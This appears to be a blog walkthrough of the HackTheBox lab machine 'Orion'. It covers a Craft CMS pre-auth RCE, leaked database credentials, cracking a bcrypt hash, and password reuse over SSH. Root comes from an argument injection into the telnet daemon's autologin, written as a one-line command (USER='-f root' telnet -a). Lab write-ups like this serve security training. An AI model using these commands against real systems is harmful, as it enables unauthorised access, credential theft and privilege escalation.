---
title: "Hackthebox Orion Walkthrough"
description: "Hackthebox Orion Walkthrough"
date: 2026-12-27 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Orion,Walkthrough,Linux]
image :
    path : /assets/img/orion/banner.png
---

- Orion is a Linux Medium Level Machine . the site runs Craft CMS , which i fingerprint from a verbose Yii 404 stack trace , and a pre auth RCE gives me a shell as www-data . the Craft .env leaks the MySQL root password , so i read the admin bcrypt hash out of the database , crack it , and reuse the plaintext to SSH in as adam for the user flag . for root there is an inetutils telnet daemon listening on localhost that is vulnerable to an autologin argument injection , letting me log straight in as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows SSH and an nginx server redirecting to orion.htb .

```
nmap -sC -sV -p- 10.129.244.146 --min-rate=5000
```

```
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://orion.htb/
```

A 404 page returns a full Yii framework stack trace with `X-Powered-By: Craft CMS` , which tells me the backend is Craft CMS built on Yii .

```
X-Powered-By: Craft CMS
yii\web\NotFoundHttpException: Page not found. in /var/www/html/craft/vendor/craftcms/cms/src/web/Request.php:1409
```

![](/assets/img/orion/20260624164645.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

Craft CMS is vulnerable to the pre auth RCE CVE-2025-32432 . a scanner confirms the target is exploitable and even leaks the database name and home directory .

```
python3 craftcms_rce.py -u http://orion.htb/
```

```
[+] VULNERABLE: http://orion.htb/
    CRAFT_DB_DATABASE: orion
    HOME Directory: /var/www
```

![](/assets/img/orion/20260624165345.png)

Using the metasploit module for the same CVE i get a shell as www-data . the Craft `.env` on disk leaks the MySQL root password .

```
cat /var/www/html/craft/.env
```

```
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
```

i log into MySQL and dump the Craft users table , which holds the admin's bcrypt hash and shows the account belongs to adam .

```
mysql -u root -p'SuperSecureCraft123Pass!' -h 127.0.0.1 -P 3306 orion
MariaDB [orion]> select * from users;
```

```
| username | email          | password
| admin    | adam@orion.htb | $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS
```

Cracking the bcrypt hash with hashcat recovers the plaintext .

```
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
```

```
$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS:darkangel
```

That password works for adam over SSH , giving me the user flag .

```
ssh adam@orion.htb
adam@orion:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

Local enumeration shows a service listening on `127.0.0.1:23` , an inetutils telnet daemon . this version is vulnerable to CVE-2026-24061 , an argument injection in the autologin feature where a crafted USER environment value is passed straight through to login .

```
tcp        0      0 127.0.0.1:23            0.0.0.0:*               LISTEN
```

By setting USER to `-f root` and using the `-a` autologin flag , the injected `-f root` tells login to trust the connection and log me in as root with no password .

```
adam@orion:~$ USER='-f root' telnet -a 127.0.0.1
```

```
root@orion:~# cat /root/root.txt
```

![](/assets/img/orion/20260624172921.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
